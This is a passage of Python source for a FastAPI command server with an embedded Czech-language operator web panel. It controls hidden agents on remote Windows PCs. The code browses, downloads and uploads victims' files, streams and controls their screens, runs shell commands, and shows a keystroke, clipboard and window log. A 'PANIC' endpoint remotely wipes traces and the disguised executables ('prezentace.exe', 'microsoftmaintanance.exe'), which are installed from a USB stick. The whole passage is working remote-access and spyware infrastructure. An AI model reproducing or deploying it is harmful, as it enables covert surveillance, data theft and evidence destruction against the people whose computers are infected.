async def shutdown_agent(request: Request):
    body = await request.json()
    agent_id = body.get("agent_id")
    if not agent_id or agent_id not in AGENTS:
        raise HTTPException(status_code=404, detail="Počítač není připojen.")
    try:
        await send_rpc(agent_id, "shutdown", {}, timeout=5.0)
    except Exception:
        pass
    agent = AGENTS.pop(agent_id, None)
    if agent:
        try:
            await agent.ws.close()
        except Exception:
            pass
    return {"ok": True}


@app.post("/api/agents/panic", dependencies=[Depends(verify_auth)])
async def panic_agent(request: Request):
    body = await request.json()
    agent_id = str(body.get("agent_id") or "").strip()
    if not agent_id:
        raise HTTPException(status_code=400, detail="Chybí agent_id.")

    AGENT_ALIASES.pop(agent_id, None)
    _save_aliases(AGENT_ALIASES)
    PERSISTENT_FEEDS.pop(agent_id, None)

    wipe_dispatched = False
    if agent_id in AGENTS:
        try:
            await send_rpc(
                agent_id,
                "shell",
                {"command": _build_remote_wipe_shell_command()},
                timeout=6.0,
            )
            wipe_dispatched = True
        except Exception:
            pass

    agent = AGENTS.pop(agent_id, None)
    if agent:
        try:
            await agent.ws.close(code=1000)
        except Exception:
            pass

    return {"ok": True, "wipe_dispatched": wipe_dispatched, "reinstall_allowed": True}


@app.get("/api/files/list", dependencies=[Depends(verify_auth)])
async def proxy_list(agent_id: str, path: str = ""):
    return await send_rpc(agent_id, "list", {"path": path}, timeout=60.0)


@app.get("/api/files/download", dependencies=[Depends(verify_auth)])
async def proxy_download(agent_id: str, path: str):
    data = await send_rpc(agent_id, "download", {"path": path}, timeout=90.0)
    raw_bytes = base64.b64decode(data["b64"])
    safe_name = _sanitize_filename(data.get("filename", "soubor.bin"), "soubor.bin")
    return Response(
        content=raw_bytes,
        media_type="application/octet-stream",
        headers={"Content-Disposition": f'attachment; filename="{safe_name}"'},
    )


@app.get("/api/files/zip", dependencies=[Depends(verify_auth)])
async def proxy_zip(agent_id: str, path: str):
    data = await send_rpc(agent_id, "zip", {"path": path}, timeout=120.0)
    raw_bytes = base64.b64decode(data["b64"])
    safe_name = _sanitize_filename(data.get("filename", "archiv.zip"), "archiv.zip")
    return Response(
        content=raw_bytes,
        media_type="application/zip",
        headers={"Content-Disposition": f'attachment; filename="{safe_name}"'},
    )


@app.post("/api/files/upload", dependencies=[Depends(verify_auth)])
async def proxy_upload(agent_id: str = Form(...), parent: str = Form(...), files: list[UploadFile] = File(...)):
    uploaded = []
    for uf in files:
        content = await uf.read()
        if len(content) > 25 * 1024 * 1024:
            raise HTTPException(status_code=413, detail="Soubor je příliš velký (max 25 MB).")
        safe_name = _sanitize_filename(uf.filename or "soubor.bin", "soubor.bin")
        await send_rpc(
            agent_id,
            "upload",
            {
                "parent": parent,
                "filename": safe_name,
                "b64": base64.b64encode(content).decode("ascii"),
            },
            timeout=90.0,
        )
        uploaded.append(safe_name)
    return {"uploaded": uploaded}


@app.get("/api/screen/frame", dependencies=[Depends(verify_auth)])
async def proxy_screen_frame(agent_id: str, quality: int = 48, scale: float = 0.65):
    agent = AGENTS.get(agent_id)
    if not agent:
        raise HTTPException(status_code=404, detail="Počítač není připojen.")
    safe_quality = max(10, min(95, quality))
    safe_scale = max(0.2, min(1.0, scale))
    async with agent.screen_lock:
        data = await send_rpc(
            agent_id,
            "screen_frame",
            {"quality": safe_quality, "scale": safe_scale},
            timeout=25.0,
            drop_on_timeout=False,
        )
    try:
        img_bytes = base64.b64decode(data["b64"])
    except Exception:
        raise HTTPException(status_code=400, detail="Neplatný snímek z počítače.")
    return Response(
        content=img_bytes,
        media_type="image/jpeg",
        headers={"X-Screen-W": str(int(data.get("w", 0))), "X-Screen-H": str(int(data.get("h", 0)))},
    )


@app.post("/api/screen/input", dependencies=[Depends(verify_auth)])
async def proxy_screen_input(request: Request):
    body = await request.json()
    agent_id = body.pop("agent_id", None)
    if not agent_id:
        raise HTTPException(status_code=400, detail="Chybí agent_id.")
    return await send_rpc(agent_id, "screen_input", body, timeout=8.0)


HTML_PAGE = """<!DOCTYPE html>
<html lang="cs">
<head>
  <meta charset="UTF-8" />
  <meta name="viewport" content="width=device-width, initial-scale=1.0" />
  <meta name="robots" content="noindex, nofollow, noarchive" />
  <title>Prezentace</title>
  <style>
    :root {
      --bg: #0b1120; --panel: #162032; --panel-2: #1e293b;
      --text: #f8fafc; --muted: #94a3b8; --accent: #38bdf8;
      --accent-2: #0284c7; --border: #334155; --ok: #22c55e; --panic: #dc2626;
    }
    * { box-sizing: border-box; }
    body { margin: 0; font-family: Inter, system-ui, sans-serif; background: var(--bg); color: var(--text); }
    header {
      background: var(--panel); border-bottom: 1px solid var(--border);
      padding: 14px 20px; display: flex; flex-wrap: wrap; gap: 12px;
      align-items: center; justify-content: space-between;
    }
    .brand { font-weight: 700; font-size: 1.15rem; display: flex; align-items: center; gap: 10px; flex-wrap: wrap; }
    .dot { width: 10px; height: 10px; border-radius: 50%; background: var(--ok); display: inline-block; }
    select, input, button {
      background: var(--panel-2); color: var(--text); border: 1px solid var(--border);
      border-radius: 8px; padding: 8px 12px; font-size: 0.9rem;
    }
    button { cursor: pointer; font-weight: 500; }
    button:hover { border-color: var(--accent); }
    button.primary { background: var(--accent-2); border-color: var(--accent); }
    button.tab-active { background: var(--accent-2); border-color: var(--accent); }
    button.blackbtn { background: #090d16; border-color: #64748b; font-weight: 700; }
    button.panic { background: var(--panic); border-color: #fca5a5; font-weight: 700; }
    main { max-width: 1320px; margin: 18px auto; padding: 0 16px; }
    .nav-bar {
      display: flex; flex-wrap: wrap; gap: 8px; align-items: center;
      background: var(--panel); border: 1px solid var(--border);
      border-radius: 10px; padding: 10px 14px; margin-bottom: 12px;
    }
    .crumb { color: var(--accent); cursor: pointer; text-decoration: underline; }
    table {
      width: 100%; border-collapse: collapse; background: var(--panel);
      border: 1px solid var(--border); border-radius: 10px; overflow: hidden;
    }
    th, td { padding: 10px 12px; border-bottom: 1px solid var(--border); text-align: left; }
    th { background: var(--panel-2); color: var(--muted); font-size: 0.85rem; }
    .name-link { cursor: pointer; font-weight: 500; }
    .name-link.dir { color: #7dd3fc; text-decoration: underline; }
    .actions { display: flex; gap: 6px; flex-wrap: wrap; }
    .actions button { padding: 5px 9px; font-size: 0.8rem; }
    #screenWrap, #keyLogBox, #cmdOut, #userInfoBox {
      background: #050811; border: 1px solid var(--border); border-radius: 10px;
      padding: 12px;
    }
    #screenWrap { text-align: center; }
    #keyLogBox, #cmdOut, #userInfoBox { max-height: 65vh; overflow-y: auto; font-family: Consolas, monospace; font-size: 0.9rem; line-height: 1.5; white-space: pre-wrap; }
    .key-line { padding: 2px 4px; border-bottom: 1px solid #131c2e; }
    .key-time { color: var(--accent); margin-right: 10px; }
    #remoteCanvas {
      max-width: 100%; max-height: 76vh; border-radius: 6px; cursor: crosshair;
      border: 1px solid #1e293b; display: inline-block;
    }
    .screen-bar {
      display: flex; flex-wrap: wrap; gap: 8px; justify-content: center; margin-bottom: 10px;
    }
    #status { color: var(--ok); margin-bottom: 10px; min-height: 20px; font-size: 0.9rem; }
  </style>
</head>
<body>
  <header>
    <div class="brand">
      <span class="dot"></span>
      <span>Prezentace</span>
      <select id="agentSelect" onchange="onAgentChange()"></select>
      <button onclick="renameCurrentAgent()">Přejmenovat PC</button>
      <button onclick="refreshAgents()">Obnovit seznam PC</button>
      <button onclick="testTelegram()">Test Telegramu</button>
    </div>
    <div style="display:flex;gap:8px;flex-wrap:wrap;">
      <button id="tabFilesBtn" class="tab-active" onclick="switchTab('files')">Úložiště a soubory</button>
      <button id="tabScreenBtn" onclick="switchTab('screen')">Full Control obrazovka</button>
      <button id="tabCmdBtn" onclick="switchTab('cmd')">Příkazový řádek</button>
      <button id="tabUserBtn" onclick="switchTab('user')">Dění na PC</button>
      <button id="tabFeedBtn" onclick="switchTab('feed')">Log aktivit</button>
      <button class="blackbtn" onclick="triggerBlack('show')">Černá obrazovka</button>
      <button onclick="triggerBlack('hide')">Zrušit černou</button>
      <button class="panic" onclick="triggerPanic()">PANIC BUTTON</button>
    </div>
  </header>

  <main>
    <div id="status"></div>

    <section id="filesSection">
      <div class="nav-bar" style="justify-content:space-between;">
        <div id="breadcrumbs"></div>
        <div style="display:flex;gap:8px;flex-wrap:wrap;">
          <button id="zipBtn" style="display:none;" onclick="downloadZip(currentPath)">Stáhnout složku .ZIP</button>
          <label class="primary" style="padding:7px 12px;border-radius:8px;cursor:pointer;border:1px solid var(--accent);">
            Nahrát soubory
            <input type="file" multiple hidden onchange="uploadFiles(this.files)" />
          </label>
        </div>
      </div>
      <table>
        <thead>
          <tr><th>Název</th><th>Typ</th><th>Velikost</th><th>Akce</th></tr>
        </thead>
        <tbody id="fileRows"></tbody>
      </table>
    </section>

    <section id="screenSection" style="display:none;">
      <div class="screen-bar">
        <button class="primary" onclick="toggleStream()" id="streamBtn">Spustit živý přenos</button>
        <button onclick="fetchFrameOnce()">Snímek hned</button>
        <label style="display:inline-flex;align-items:center;gap:6px;font-size:0.88rem;">
          <input type="checkbox" id="followMouseChk" /> Sledovat pohyb myši
        </label>
        <button onclick="sendScroll(300)">Kolečko nahoru</button>
        <button onclick="sendScroll(-300)">Kolečko dolů</button>
        <input type="text" id="typeTextInput" placeholder="Text k napsání na PC..." style="width:220px;" onkeydown="if(event.key==='Enter') sendText()" />
        <button onclick="sendText()">Odeslat text</button>
        <button onclick="sendSpecialKey('enter')">Enter</button>
        <button onclick="sendSpecialKey('backspace')">Backspace</button>
        <button onclick="sendSpecialKey('escape')">Esc</button>
        <button onclick="sendSpecialKey('win')">Win</button>
        <button onclick="sendHotkey(['ctrl','c'])">Ctrl+C</button>
        <button onclick="sendHotkey(['ctrl','v'])">Ctrl+V</button>
        <button onclick="sendHotkey(['alt','tab'])">Alt+Tab</button>
      </div>
      <div id="screenWrap">
        <img id="remoteCanvas" alt="Klikni na Snímek hned nebo Spustit živý přenos" />
      </div>
    </section>

    <section id="cmdSection" style="display:none;">
      <div class="nav-bar">
        <strong id="cmdCwd">C:\\</strong>
        <input type="text" id="cmdInput" placeholder="Zadej příkaz (např. dir, whoami, ipconfig, start notepad)..." style="flex:1;min-width:260px;" onkeydown="if(event.key==='Enter') runCmd()" />
        <button class="primary" onclick="runCmd()">Spustit</button>
        <button onclick="clearCmdOut()">Vyčistit výstup</button>
      </div>
      <div id="cmdOut"></div>
    </section>

    <section id="userSection" style="display:none;">
      <div class="nav-bar">
        <button class="primary" onclick="loadProcesses()">Běžící programy a procesy</button>
        <button onclick="loadUserFolders()">Nedávné v osobních složkách</button>
        <button onclick="clearUserBox()">Vyčistit</button>
      </div>
      <div id="userInfoBox"></div>
    </section>

    <section id="feedSection" style="display:none;">
      <div class="nav-bar" style="justify-content:space-between;">
        <span>Klávesy, myš, aktivní okna a schránka (uloženo i v %TEMP%\\Prezentace\\input_log.txt)</span>
        <div style="display:flex;gap:8px;">
          <button class="primary" onclick="downloadInputLog()">Stáhnout log</button>
          <button onclick="pollFeed()">Obnovit log</button>
          <button onclick="clearLogEverywhere()">Smazat log</button>
          <button class="panic" onclick="triggerPanic()">PANIC BUTTON</button>
        </div>
      </div>
      <div id="keyLogBox"></div>
    </section>
  </main>

  <script>
    const _k = "__ui_session_token_v3";

    function _initToken() {
      const params = new URLSearchParams(window.location.search);
      const qVal = (params.get("__v") || "").trim();
      if (qVal) {
        try { localStorage.setItem(_k, qVal); } catch (e) {}
        params.delete("__v");
        const qs = params.toString();
        window.history.replaceState({}, "", window.location.pathname + (qs ? `?${qs}` : ""));
        return qVal;
      }
      try {
        const sVal = (localStorage.getItem(_k) || "").trim();
        if (sVal) return sVal;
      } catch (e) {}
      return "";
    }

    const _token = _initToken();

    function apiFetch(url, options = {}) {
      const headers = new Headers(options.headers || {});
      if (_token) headers.set("X-Client-Auth", _token);
      return fetch(url, { ...options, headers, credentials: "same-origin" });
    }

    function buildApiUrl(pathWithQuery) {
      if (!_token) return pathWithQuery;
      const sep = pathWithQuery.includes("?") ? "&" : "?";
      return `${pathWithQuery}${sep}__v=${encodeURIComponent(_token)}`;
    }

    let currentAgent = "";
    let currentPath = "";
    let streaming = false;
    let fetchingFrame = false;
    let streamTimer = null;
    let lastMoveSent = 0;
    let lastRenderedCount = -1;
    let agentsCache = [];

    function setStatus(msg, isErr = false) {
      const el = document.getElementById("status");
      el.style.color = isErr ? "#f87171" : "#4ade80";
      el.textContent = msg;
    }

    async function renameCurrentAgent() {
      if (!currentAgent) return setStatus("Žádné připojené PC.", true);
      const curObj = agentsCache.find(a => a.id === currentAgent);
      const currentLabel = curObj ? (curObj.custom_name || curObj.hostname) : currentAgent;
      const nextName = prompt("Zadej nový název pro toto PC (nech prázdné pro obnovení původního názvu):", currentLabel);
      if (nextName === null) return;

      try {
        const res = await apiFetch("/api/agents/rename", {
          method: "POST",
          headers: { "Content-Type": "application/json" },
          body: JSON.stringify({ agent_id: currentAgent, name: nextName.trim() })
        });
        const data = await res.json().catch(() => ({}));
        if (res.ok) {
          setStatus(`Název PC nastaven na: ${data.display_name || nextName.trim() || currentAgent}`);
          await refreshAgents();
        } else {
          setStatus(data.detail || "Přejmenování selhalo.", true);
        }
      } catch (e) {
        setStatus("Chyba při přejmenování PC.", true);
      }
    }

    async function testTelegram() {
      try {
        const res = await apiFetch("/api/notifications/test", { method: "POST" });
        const data = await res.json().catch(() => ({}));
        if (res.ok) {
          setStatus("Testovací zpráva byla odeslána do Telegramu.");
        } else {
          setStatus(data.detail || "Test Telegramu selhal.", true);
        }
      } catch (e) {
        setStatus("Chyba při testování Telegramu.", true);
      }
    }

    async function refreshAgents() {
      try {
        const res = await apiFetch("/api/agents");
        if (!res.ok) return;
        const data = await res.json();
        agentsCache = data.agents || [];
        const sel = document.getElementById("agentSelect");
        const prev = sel.value;
        sel.innerHTML = "";
        if (!agentsCache.length) {
          const opt = document.createElement("option");
          opt.value = "";
          opt.textContent = "Žádné připojené PC";
          sel.appendChild(opt);
          currentAgent = "";
          document.getElementById("fileRows").innerHTML = "";
          return;
        }
        for (const a of agentsCache) {
          const opt = document.createElement("option");
          opt.value = a.id;
          const title = a.display_name || a.hostname;
          const suffix = a.custom_name ? ` [${a.hostname}]` : "";
          opt.textContent = `${title}${suffix} — ${a.os}`;
          sel.appendChild(opt);
        }
        if (agentsCache.some(a => a.id === prev)) sel.value = prev;
        const nextAgent = sel.value;
        if (nextAgent && nextAgent !== currentAgent) {
          currentAgent = nextAgent;
          currentPath = "";
          lastRenderedCount = -1;
          loadDir("");
          pollFeed();
        } else if (!currentAgent && nextAgent) {
          currentAgent = nextAgent;
          loadDir("");
          pollFeed();
        }
      } catch (e) {}
    }

    function onAgentChange() {
      currentAgent = document.getElementById("agentSelect").value;
      currentPath = "";
      lastRenderedCount = -1;
      loadDir("");
      pollFeed();
    }

    function downloadInputLog() {
      if (!currentAgent) return setStatus("Žádné připojené PC.", true);
      window.location.href = buildApiUrl(`/api/agents/download-log?agent_id=${encodeURIComponent(currentAgent)}`);
    }

    async function triggerBlack(mode) {
      if (!currentAgent) return setStatus("Žádné připojené PC.", true);
      const res = await apiFetch("/api/agents/black", {
        method: "POST",
        headers: { "Content-Type": "application/json" },
        body: JSON.stringify({ agent_id: currentAgent, mode, seconds: 0 })
      });
      if (res.ok) {
        setStatus(mode === "show" ? "Černá obrazovka zapnuta na cílovém PC." : "Černá obrazovka vypnuta.");
      } else {
        setStatus("Nepodařilo se změnit stav černé obrazovky.", true);
      }
    }

    async function loadProcesses() {
      if (!currentAgent) return;
      const res = await apiFetch("/api/agents/processes", {
        method: "POST",
        headers: { "Content-Type": "application/json" },
        body: JSON.stringify({ agent_id: currentAgent })
      });
      const data = await res.json();
      document.getElementById("userInfoBox").textContent = data.output || "Žádná data.";
    }

    async function loadUserFolders() {
      if (!currentAgent) return;
      const res = await apiFetch("/api/agents/user-folders", {
        method: "POST",
        headers: { "Content-Type": "application/json" },
        body: JSON.stringify({ agent_id: currentAgent })
      });
      const data = await res.json();
      document.getElementById("userInfoBox").textContent = data.output || "Žádná data.";
    }

    function clearUserBox() {
      document.getElementById("userInfoBox").textContent = "";
    }

    async function runCmd() {
      const inp = document.getElementById("cmdInput");
      const command = inp.value.trim();
      if (!command || !currentAgent) return;
      inp.value = "";
      const out = document.getElementById("cmdOut");
      out.textContent += `> ${command}\n`;
      const res = await apiFetch("/api/agents/shell", {
        method: "POST",
        headers: { "Content-Type": "application/json" },
        body: JSON.stringify({ agent_id: currentAgent, command })
      });
      const data = await res.json();
      if (res.ok) {
        if (data.output) out.textContent += data.output + (data.output.endsWith("\\n") ? "" : "\\n");
        if (data.cwd) document.getElementById("cmdCwd").textContent = data.cwd;
      } else {
        out.textContent += `Chyba: ${data.detail || "neznámá chyba"}\n`;
      }
      out.scrollTop = out.scrollHeight;
    }

    function clearCmdOut() {
      document.getElementById("cmdOut").textContent = "";
    }

    async function clearLogEverywhere() {
      if (!currentAgent) return;
      const res = await apiFetch("/api/agents/clear-log", {
        method: "POST",
        headers: { "Content-Type": "application/json" },
        body: JSON.stringify({ agent_id: currentAgent })
      });
      if (res.ok) {
        lastRenderedCount = 0;
        document.getElementById("keyLogBox").innerHTML = "";
        setStatus("Log aktivit byl vymazán na webu i na PC.");
      } else {
        setStatus("Nepodařilo se smazat log na PC.", true);
      }
    }

    async function triggerPanic() {
      if (!currentAgent) return setStatus("Žádné připojené PC.", true);
      if (!confirm("PANIC: Smaže na PC stopy, logy, úlohy i prezentace.exe / microsoftmaintanance.exe. Při spuštění instalovat_prezentaci.bat z flashky se bude moci znovu připojit. Pokračovat?")) return;
      const targetId = currentAgent;
      if (streaming) toggleStream();
      const res = await apiFetch("/api/agents/panic", {
        method: "POST",
        headers: { "Content-Type": "application/json" },
        body: JSON.stringify({ agent_id: targetId })
      });
      if (res.ok) {
        currentAgent = "";
        lastRenderedCount = -1;
        setStatus("PANIC spuštěn: zařízení vyčištěno, po spuštění instalovat_prezentaci.bat z flashky se znovu připojí.", true);
        document.getElementById("keyLogBox").innerHTML = "";
        document.getElementById("fileRows").innerHTML = "";
        document.getElementById("cmdOut").textContent = "";
        document.getElementById("userInfoBox").textContent = "";
        const img = document.getElementById("remoteCanvas");
        if (img && img.src && img.src.startsWith("blob:")) URL.revokeObjectURL(img.src);
        if (img) img.removeAttribute("src");
        refreshAgents();
      } else {
        setStatus("Nepodařilo se odeslat PANIC příkaz.", true);
      }
    }

    function switchTab(tab) {
      document.getElementById("filesSection").style.display = tab === "files" ? "block" : "none";
      document.getElementById("screenSection").style.display = tab === "screen" ? "block" : "none";
      document.getElementById("cmdSection").style.display = tab === "cmd" ? "block" : "none";
      document.getElementById("userSection").style.display = tab === "user" ? "block" : "none";
      document.getElementById("feedSection").style.display = tab === "feed" ? "block" : "none";
      document.getElementById("tabFilesBtn").className = tab === "files" ? "tab-active" : "";
      document.getElementById("tabScreenBtn").className = tab === "screen" ? "tab-active" : "";
      document.getElementById("tabCmdBtn").className = tab === "cmd" ? "tab-active" : "";
      document.getElementById("tabUserBtn").className = tab === "user" ? "tab-active" : "";
      document.getElementById("tabFeedBtn").className = tab === "feed" ? "tab-active" : "";
      if (tab !== "screen" && streaming) toggleStream();
      if (tab === "screen" && currentAgent) fetchFrameOnce();
      if (tab === "feed") {
        lastRenderedCount = -1;
        pollFeed();
      }
      if (tab === "cmd") document.getElementById("cmdInput").focus();
      if (tab === "user") loadProcesses();
    }

    async function pollFeed() {
      if (!currentAgent) return;
      try {
        const res = await apiFetch(`/api/agents/feed?agent_id=${encodeURIComponent(currentAgent)}&t=${Date.now()}`);
        if (!res.ok) return;
        const data = await res.json();
        const events = data.events || [];
        if (events.length === lastRenderedCount) return;
        lastRenderedCount = events.length;
        const box = document.getElementById("keyLogBox");
        const frag = document.createDocumentFragment();
        for (const ev of events) {
          const row = document.createElement("div");
          row.className = "key-line";
          const tSpan = document.createElement("span");
          tSpan.className = "key-time";
          tSpan.textContent = ev.time || "";
          const xSpan = document.createElement("span");
          xSpan.textContent = ev.text || "";
          row.append(tSpan, xSpan);
          frag.appendChild(row);
        }
        box.innerHTML = "";
        box.appendChild(frag);
        box.scrollTop = box.scrollHeight;
      } catch (e) {}
    }

    function renderBreadcrumbs(pathStr) {
      const box = document.getElementById("breadcrumbs");
      box.innerHTML = "";
      document.getElementById("zipBtn").style.display = pathStr ? "inline-block" : "none";

      const root = document.createElement("span");
      root.className = "crumb";
      root.textContent = "ÚLOŽIŠTĚ ZAŘÍZENÍ";
      root.onclick = () => loadDir("");
      box.appendChild(root);

      if (!pathStr) return;
      const parts = pathStr.split("/").filter(Boolean);
      let acc = "";
      for (const p of parts) {
        acc = acc ? `${acc}/${p}` : p;
        const sep = document.createElement("span");
        sep.textContent = " / ";
        box.appendChild(sep);
        const link = document.createElement("span");
        link.className = "crumb";
        link.textContent = p;
        const t = acc;
        link.onclick = () => loadDir(t);
        box.appendChild(link);
      }
    }

    async function loadDir(relPath = "") {
      if (!currentAgent) return;
      currentPath = relPath;
      renderBreadcrumbs(relPath);
      const res = await apiFetch(`/api/files/list?agent_id=${encodeURIComponent(currentAgent)}&path=${encodeURIComponent(relPath)}`);
      if (!res.ok) return setStatus("Nepodařilo se načíst úložiště.", true);
      const data = await res.json();
      const tbody = document.getElementById("fileRows");
      tbody.innerHTML = "";

      if (currentPath) {
        const parent = currentPath.includes("/") ? currentPath.slice(0, currentPath.lastIndexOf("/")) : "";
        const tr = document.createElement("tr");
        const td = document.createElement("td");
        td.colSpan = 4;
        const backSpan = document.createElement("span");
        backSpan.className = "name-link dir";
        backSpan.textContent = ".. (Zpět)";
        backSpan.onclick = () => loadDir(parent);
        td.appendChild(backSpan);
        tr.appendChild(td);
        tbody.appendChild(tr);
      }

      for (const item of data.items) {
        const tr = document.createElement("tr");
        const nameTd = document.createElement("td");
        const span = document.createElement("span");
        span.className = "name-link" + (item.is_dir ? " dir" : "");
        span.textContent = (item.is_dir ? "📁 " : "📄 ") + item.name;
        if (item.is_dir) span.onclick = () => loadDir(item.path);
        nameTd.appendChild(span);

        const typeTd = document.createElement("td");
        typeTd.textContent = item.type_label;

        const sizeTd = document.createElement("td");
        sizeTd.textContent = item.size_human;

        const actTd = document.createElement("td");
        const actDiv = document.createElement("div");
        actDiv.className = "actions";
        if (item.is_dir) {
          const openB = document.createElement("button");
          openB.textContent = "Otevřít";
          openB.onclick = () => loadDir(item.path);
          actDiv.appendChild(openB);

          const zipB = document.createElement("button");
          zipB.textContent = "Stáhnout .ZIP";
          zipB.onclick = () => downloadZip(item.path);
          actDiv.appendChild(zipB);
        } else {
          const dlB = document.createElement("button");
          dlB.className = "primary";
          dlB.textContent = "Stáhnout";
          dlB.onclick = () => window.location.href = buildApiUrl(`/api/files/download?agent_id=${encodeURIComponent(currentAgent)}&path=${encodeURIComponent(item.path)}`);
          actDiv.appendChild(dlB);
        }
        actTd.appendChild(actDiv);
        tr.append(nameTd, typeTd, sizeTd, actTd);
        tbody.appendChild(tr);
      }
    }

    function downloadZip(p) {
      window.location.href = buildApiUrl(`/api/files/zip?agent_id=${encodeURIComponent(currentAgent)}&path=${encodeURIComponent(p)}`);
    }

    async function uploadFiles(fileList) {
      if (!currentAgent || !currentPath || !fileList.length) {
        return setStatus("Nejdřív otevři konkrétní disk nebo složku.", true);
      }
      const fd = new FormData();
      fd.append("agent_id", currentAgent);
      fd.append("parent", currentPath);
      for (const f of fileList) fd.append("files", f);
      setStatus("Nahrávám soubory...");
      const res = await apiFetch("/api/files/upload", { method: "POST", body: fd });
      if (res.ok) {
        setStatus("Nahráno.");
        loadDir(currentPath);
      } else {
        setStatus("Chyba při nahrávání.", true);
      }
    }

    async function fetchFrameOnce() {
      if (!currentAgent || fetchingFrame) return false;
      fetchingFrame = true;
      try {
        const res = await apiFetch(`/api/screen/frame?agent_id=${encodeURIComponent(currentAgent)}&quality=48&scale=0.65&t=${Date.now()}`);
        if (!res.ok) {
          const err = await res.json().catch(() => ({}));
          setStatus(err.detail || `Přenos snímku selhal (${res.status}).`, true);
          return false;
        }
        const blob = await res.blob();
        const url = URL.createObjectURL(blob);
        const img = document.getElementById("remoteCanvas");
        const old = img.src;
        img.src = url;
        if (old && old.startsWith("blob:")) URL.revokeObjectURL(old);
        return true;
      } catch (e) {
        setStatus("Chyba spojení při načítání snímku.", true);
        return false;
      } finally {
        fetchingFrame = false;
      }
    }

    async function streamLoop() {
      if (!streaming || !currentAgent) return;
      const ok = await fetchFrameOnce();
      if (!streaming) return;
      streamTimer = setTimeout(streamLoop, ok ? 700 : 2000);
    }

    function toggleStream() {
      if (!currentAgent) return setStatus("Žádné připojené PC.", true);
      streaming = !streaming;
      document.getElementById("streamBtn").textContent = streaming ? "Zastavit přenos" : "Spustit živý přenos";
      if (streaming) streamLoop();
      else clearTimeout(streamTimer);
    }

    async function postScreenInput(payload, labelForStatus = "") {
      if (!currentAgent) return setStatus("Žádné připojené PC.", true);
      try {
        const res = await apiFetch("/api/screen/input", {
          method: "POST",
          headers: { "Content-Type": "application/json" },
          body: JSON.stringify({ agent_id: currentAgent, ...payload })
        });
        if (!res.ok) {
          const err = await res.json().catch(() => ({}));
          setStatus(`Ovládání selhalo: ${err.detail || res.status}`, true);
          return;
        }
        const data = await res.json().catch(() => ({}));
        if (labelForStatus) {
          const coords = (data.x !== undefined && data.y !== undefined) ? ` (${data.x}, ${data.y})` : "";
          setStatus(`${labelForStatus}${coords}`);
        }
      } catch (e) {
        setStatus("Chyba při odesílání ovládání.", true);
      }
    }

    function getNormalizedCoords(e) {
      const rect = e.target.getBoundingClientRect();
      if (!rect.width || !rect.height) return null;
      const nx = Math.max(0, Math.min(1, (e.clientX - rect.left) / rect.width));
      const ny = Math.max(0, Math.min(1, (e.clientY - rect.top) / rect.height));
      return { nx, ny };
    }

    const canvasEl = document.getElementById("remoteCanvas");
    canvasEl.addEventListener("click", async (e) => {
      const c = getNormalizedCoords(e);
      if (!c) return;
      await postScreenInput({ type: "click", nx: c.nx, ny: c.ny, button: "left" }, "Levé kliknutí");
    });

    canvasEl.addEventListener("contextmenu", async (e) => {
      e.preventDefault();
      const c = getNormalizedCoords(e);
      if (!c) return;
      await postScreenInput({ type: "click", nx: c.nx, ny: c.ny, button: "right" }, "Pravé kliknutí");
    });

    canvasEl.addEventListener("dblclick", async (e) => {
      const c = getNormalizedCoords(e);
      if (!c) return;
      await postScreenInput({ type: "double_click", nx: c.nx, ny: c.ny }, "Dvojklik");
    });

    canvasEl.addEventListener("mousemove", async (e) => {
      if (!currentAgent || !document.getElementById("followMouseChk").checked) return;
      const now = Date.now();
      if (now - lastMoveSent < 120) return;
      lastMoveSent = now;
      const c = getNormalizedCoords(e);
      if (!c) return;
      postScreenInput({ type: "move", nx: c.nx, ny: c.ny }, "");
    });

    async function sendScroll(dy) {
      await postScreenInput({ type: "scroll", dy }, dy > 0 ? "Kolečko nahoru" : "Kolečko dolů");
    }

    async function sendText() {
      const inp = document.getElementById("typeTextInput");
      const txt = inp.value;
      if (!txt) return;
      await postScreenInput({ type: "text", text: txt }, "Text odeslán");
      inp.value = "";
    }

    async function sendSpecialKey(key) {
      await postScreenInput({ type: "key", key }, `Klávesa ${key}`);
    }

    async function sendHotkey(keys) {
      await postScreenInput({ type: "hotkey", keys }, `Zkratka ${keys.join("+")}`);
    }

    refreshAgents();
    setInterval(refreshAgents, 5000);
    setInterval(pollFeed, 1000);
  </script>
</body>
</html>
"""


@app.get("/", response_class=HTMLResponse)
async def root_ui(request: Request, _user: str = Depends(verify_auth)):
    return Response(content=HTML_PAGE, media_type="text/html; charset=utf-8")


if __name__ == "__main__":
    uvicorn.run(app, host="0.0.0.0", port=PORT)
